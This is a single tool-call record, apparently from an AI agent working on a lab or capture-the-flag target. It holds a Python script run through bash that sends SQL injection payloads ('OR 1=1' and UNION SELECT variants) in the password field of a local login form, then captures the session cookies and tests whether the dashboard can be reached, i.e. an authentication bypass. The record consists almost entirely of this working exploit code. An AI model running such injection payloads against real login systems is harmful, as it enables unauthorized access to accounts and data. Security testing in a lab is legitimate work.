# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse, http.cookiejar\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\ndef post(u,p):\n    data=urllib.parse.urlencode({'username':u,'password':p,'submit':'submit'}).encode()\n    return op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n# password 参数注入测试\nprint('pw-inj exists:', post('admin', \"wrong' OR '1'='1\"))\nprint('pw-inj union:', post('admin', \"wrong' UNION SELECT md5('zzz')-- -\"))\nprint('pw-inj plain:', post('admin', \"wrong' UNION SELECT 'zzz'-- -\"))\nfor c in cj: print('cookie',c.name,c.value)\ntry:\n    r=op.open('http://127.0.0.1:32827/dashboard.php',timeout=10)\n    d=r.read().decode()\n    print('dash',r.status,len(d),'Login' not in d[:200])\nexcept Exception as e: print('dash err',e)\nEOF","timeout":60},"identifier":"password_param_injection"}
```

